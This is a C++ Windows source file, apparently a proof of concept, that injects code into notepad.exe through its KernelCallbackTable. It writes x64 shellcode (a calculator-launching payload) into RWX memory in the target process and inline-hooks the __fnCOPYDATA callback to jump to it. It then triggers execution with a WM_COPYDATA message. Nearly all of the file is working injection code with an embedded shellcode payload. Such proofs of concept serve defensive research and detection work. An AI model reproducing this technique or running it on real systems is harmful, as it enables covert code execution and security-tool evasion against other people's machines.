#include <iostream>
#include <Windows.h>
#include <TlHelp32.h>
#include "defs.h"

// https://github.com/n0qword/win32k-callback-detouring

#define STATUS_SUCCESS ((NTSTATUS)0x00000000L)
#define STATUS_INFO_LENGTH_MISMATCH ((NTSTATUS)0xC0000004L)

using namespace std;

_NtAllocateVirtualMemory     NtAllocateVirtualMemory = NULL;
_NtOpenProcessToken          NtOpenProcessToken = NULL;
_NtAdjustPrivilegesToken     NtAdjustPrivilegesToken = NULL;
_NtClose                     NtClose = NULL;
_NtQuerySystemInformation    NtQuerySystemInformation = NULL;
_NtOpenProcess               NtOpenProcess = NULL;
_NtQueryInformationProcess   NtQueryInformationProcess = NULL;
_NtReadVirtualMemory         NtReadVirtualMemory = NULL;
_NtProtectVirtualMemory      NtProtectVirtualMemory = NULL;
_NtWriteVirtualMemory        NtWriteVirtualMemory = NULL;
_RtlAllocateHeap             RtlMalloc = NULL;
_RtlReAllocateHeap           RtlRealloc = NULL;
_RtlFreeHeap                 RtlFree = NULL;
_RtlCopyMemory               RtlCopyMemory = NULL;
_RtlFillMemory               RtlFillMemory = NULL;

// Structure to store hook state and original bytes for restoration
#define JMP_SIZE 13
typedef struct _INLANEHOOKTABLE {
    PVOID	pOriginalFunction;
    PVOID	pFunctionDetour;
    BYTE	pObjBytes[JMP_SIZE];
    DWORD	dwOldProtection;
}INLINEHOOKTABLE, * PINLINEHOOKTABLE;

unsigned char g_CalcSh[] = "\xfc\x48\x83\xe4\xf0\xe8\xc0\x00\x00\x00\x41\x51\x41\x50"
"\x52\x51\x56\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b\x52"
"\x18\x48\x8b\x52\x20\x48\x8b\x72\x50\x48\x0f\xb7\x4a\x4a"
"\x4d\x31\xc9\x48\x31\xc0\xac\x3c\x61\x7c\x02\x2c\x20\x41"
"\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x41\x51\x48\x8b\x52"
"\x20\x8b\x42\x3c\x48\x01\xd0\x8b\x80\x88\x00\x00\x00\x48"
"\x85\xc0\x74\x67\x48\x01\xd0\x50\x8b\x48\x18\x44\x8b\x40"
"\x20\x49\x01\xd0\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88\x48"
"\x01\xd6\x4d\x31\xc9\x48\x31\xc0\xac\x41\xc1\xc9\x0d\x41"
"\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39\xd1"
"\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b\x0c"
"\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x48\x01"
"\xd0\x41\x58\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41\x5a"
"\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48\x8b"
"\x12\xe9\x57\xff\xff\xff\x5d\x48\xba\x01\x00\x00\x00\x00"
"\x00\x00\x00\x48\x8d\x8d\x01\x01\x00\x00\x41\xba\x31\x8b"
"\x6f\x87\xff\xd5\xbb\xf0\xb5\xa2\x56\x41\xba\xa6\x95\xbd"
"\x9d\xff\xd5\x48\x83\xc4\x28\x3c\x06\x7c\x0a\x80\xfb\xe0"
"\x75\x05\xbb\x47\x13\x72\x6f\x6a\x00\x59\x41\x89\xda\xff"
"\xd5\x63\x61\x6c\x63\x00";

HWND getHWNDbyPID(DWORD pid) {
    HWND hWnd = NULL;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPTHREAD, 0);
    if (hSnap == INVALID_HANDLE_VALUE) return NULL;

    THREADENTRY32 te32 = { sizeof(THREADENTRY32) };
    if (Thread32First(hSnap, &te32)) {
        do {
            if (te32.th32OwnerProcessID == pid) {
                EnumThreadWindows(te32.th32ThreadID, [](HWND hwnd, LPARAM lp) -> BOOL {
                    if (IsWindowVisible(hwnd)) {
                        *(HWND*)lp = hwnd;
                        return FALSE;
                    }
                    return TRUE;
                    }, (LPARAM)&hWnd);

                if (hWnd) break;
            }
        } while (Thread32Next(hSnap, &te32));
    }

    CloseHandle(hSnap);
    return hWnd;
}

int getPIDbyProcName(const string& procName) {
    int pid = 0;
    HANDLE hSnap = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (hSnap == INVALID_HANDLE_VALUE) {
        return 0;
    }
    PROCESSENTRY32W pe32;
    pe32.dwSize = sizeof(PROCESSENTRY32W);
    if (Process32FirstW(hSnap, &pe32) != FALSE) {
        wstring wideProcName(procName.begin(), procName.end());
        do {
            if (_wcsicmp(pe32.szExeFile, wideProcName.c_str()) == 0) {
                pid = pe32.th32ProcessID;
                break;
            }
        } while (Process32NextW(hSnap, &pe32) != FALSE);
    }

    CloseHandle(hSnap);
    return pid;
}

// Read original bytes, save on the struct and change memory protection to EXECUTE_READWRITE
int InitializeHookRemote(HANDLE hProcess, PVOID pRemoteFunc, PVOID pRemoteDetour, PINLINEHOOKTABLE Hook) {

    if (!pRemoteFunc || !pRemoteDetour || !Hook || !NtProtectVirtualMemory || !NtReadVirtualMemory) return 1;

    Hook->pOriginalFunction = pRemoteFunc;
    Hook->pFunctionDetour = pRemoteDetour;

    if (NtReadVirtualMemory(hProcess, pRemoteFunc, Hook->pObjBytes, JMP_SIZE, NULL) != STATUS_SUCCESS) return 1;

    PVOID   pBaseAddress = pRemoteFunc;
    SIZE_T  sRegionSize = JMP_SIZE;
    if (NtProtectVirtualMemory(hProcess, &pBaseAddress, &sRegionSize, PAGE_EXECUTE_READWRITE, &Hook->dwOldProtection) != STATUS_SUCCESS) return 1;

    return 1;
}


int InstallHookRemote(HANDLE hProcess, PINLINEHOOKTABLE Hook) {
    if (!Hook || !Hook->pOriginalFunction || !NtWriteVirtualMemory) return 0;

    BYTE    g_Jump[] = {
        0x49, 0xBA, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, // mov r10, pRemoteDetour
        0x41, 0xFF, 0xE2                                            // jmp r10
    };

    UINT64  uPatch = (UINT64)(Hook->pFunctionDetour);
    RtlCopyMemory(&g_Jump[2], &uPatch, sizeof(uPatch));

    if (NtWriteVirtualMemory(hProcess, Hook->pOriginalFunction, g_Jump, sizeof(g_Jump), NULL) != STATUS_SUCCESS) return 1;

    printf("[+] Hook installed in remote process @ 0x%p\n", Hook->pOriginalFunction);
    return 1;
}

// Restore original bytes and memory protection
int RemoveHookRemote(HANDLE hProcess, PINLINEHOOKTABLE Hook) {
    if (!Hook || !Hook->pOriginalFunction || !NtWriteVirtualMemory || !NtProtectVirtualMemory) return 0;

    ULONG   tmpProtection = 0;
    PVOID   funcBaseAddr = Hook->pOriginalFunction;
    SIZE_T  regionSize = JMP_SIZE;

    NTSTATUS status = NtWriteVirtualMemory(hProcess, Hook->pOriginalFunction, Hook->pObjBytes, JMP_SIZE, NULL);
    NtProtectVirtualMemory(hProcess, &funcBaseAddr, &regionSize, Hook->dwOldProtection, &tmpProtection);

    return (status == STATUS_SUCCESS);
}

int main(){
    // resolve syscalls
    HMODULE ntdll = GetModuleHandleA("ntdll.dll");
    if (ntdll) {
        NtAllocateVirtualMemory = (_NtAllocateVirtualMemory)GetProcAddress(ntdll, "NtAllocateVirtualMemory");
        NtOpenProcessToken = (_NtOpenProcessToken)GetProcAddress(ntdll, "NtOpenProcessToken");
        NtAdjustPrivilegesToken = (_NtAdjustPrivilegesToken)GetProcAddress(ntdll, "NtAdjustPrivilegesToken");
        NtClose = (_NtClose)GetProcAddress(ntdll, "NtClose");
        NtQuerySystemInformation = (_NtQuerySystemInformation)GetProcAddress(ntdll, "NtQuerySystemInformation");
        NtOpenProcess = (_NtOpenProcess)GetProcAddress(ntdll, "NtOpenProcess");
        NtQueryInformationProcess = (_NtQueryInformationProcess)GetProcAddress(ntdll, "NtQueryInformationProcess");
        NtReadVirtualMemory = (_NtReadVirtualMemory)GetProcAddress(ntdll, "NtReadVirtualMemory");
        NtProtectVirtualMemory = (_NtProtectVirtualMemory)GetProcAddress(ntdll, "NtProtectVirtualMemory");
        NtWriteVirtualMemory = (_NtWriteVirtualMemory)GetProcAddress(ntdll, "NtWriteVirtualMemory");
        RtlMalloc = (_RtlAllocateHeap)GetProcAddress(ntdll, "RtlAllocateHeap");
        RtlRealloc = (_RtlReAllocateHeap)GetProcAddress(ntdll, "RtlReAllocateHeap");
        RtlFree = (_RtlFreeHeap)GetProcAddress(ntdll, "RtlFreeHeap");
        RtlCopyMemory = (_RtlCopyMemory)GetProcAddress(ntdll, "RtlCopyMemory");
        RtlFillMemory = (_RtlFillMemory)GetProcAddress(ntdll, "RtlFillMemory");
    }


    DWORD pid = getPIDbyProcName("notepad.exe");
    if (pid == 0) {
        cout << "The target process has not found " << endl;
        return 1;
    }

    HANDLE              hProcess = NULL;
    OBJECT_ATTRIBUTES   objAttr;
    CLIENT_ID           clientId = { (HANDLE)pid, 0 };
    InitializeObjectAttributes(&objAttr, NULL, 0, NULL, NULL);

    if (NtOpenProcess(&hProcess, PROCESS_ALL_ACCESS, &objAttr, &clientId) != STATUS_SUCCESS) {
        cout << "Error opening process" << endl;
        return 1;
    }

    PROCESS_BASIC_INFORMATION   pbi;
    PEB                         peb;
    KERNELCALLBACKTABLE         kct;

    if (NtQueryInformationProcess(hProcess, ProcessBasicInformation, &pbi, sizeof(pbi), NULL) != STATUS_SUCCESS ||
        NtReadVirtualMemory(hProcess, pbi.PebBaseAddress, &peb, sizeof(peb), NULL) != STATUS_SUCCESS || 
        !peb.KernelCallbackTable ||
        NtReadVirtualMemory(hProcess, peb.KernelCallbackTable, &kct, sizeof(kct), NULL) != STATUS_SUCCESS) {
        
        NtClose(hProcess);
        return 1;
    }

    printf("[+] Remote PEB found @ 0x%p\n", pbi.PebBaseAddress);
    printf("[+] KernelCallbackTable @ 0x%p\n", peb.KernelCallbackTable);
    printf("[+] _fnCOPYDATA resolved @ 0x%p\n", kct.__fnCOPYDATA);

    // Allocate RWX memory and write shellcode into the target process
    PVOID   remoteShellcodeAddr = NULL;
    SIZE_T  shellcodeSize = sizeof(g_CalcSh);

    if (NtAllocateVirtualMemory(hProcess, &remoteShellcodeAddr, 0, &shellcodeSize, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE) == STATUS_SUCCESS) {
        if (NtWriteVirtualMemory(hProcess, remoteShellcodeAddr, g_CalcSh, sizeof(g_CalcSh), NULL) == STATUS_SUCCESS) {
            printf("[+] shellcode @ 0x%p\n", remoteShellcodeAddr);

            // Apply inline hook to the __fnCOPYDATA callback
            INLINEHOOKTABLE         FnCopyDataHook = { 0 };

            if (InitializeHookRemote(hProcess, (PVOID)kct.__fnCOPYDATA, remoteShellcodeAddr, &FnCopyDataHook)) {
                if (InstallHookRemote(hProcess, &FnCopyDataHook)) {

                    // Trigger execution by sending a message that invokes the hooked callback
                    printf("[>] trigger kernel callback flag WM_COPYDATA...\n");

                    WCHAR   msg[] = L"bruh-bruh-bruh";
                    HWND    hWnd = getHWNDbyPID(pid);

                    COPYDATASTRUCT  cds = { 1, (DWORD)wcslen(msg) * 2, msg };
                    SendMessageW(hWnd, WM_COPYDATA, (WPARAM)hWnd, (LPARAM)&cds);

                    // Restore original function to maintain process stability
                    RemoveHookRemote(hProcess, &FnCopyDataHook);
                }
            }
        }
    }
    NtClose(hProcess);
    printf("[+] Execution finished.\n");
    return 0;
}

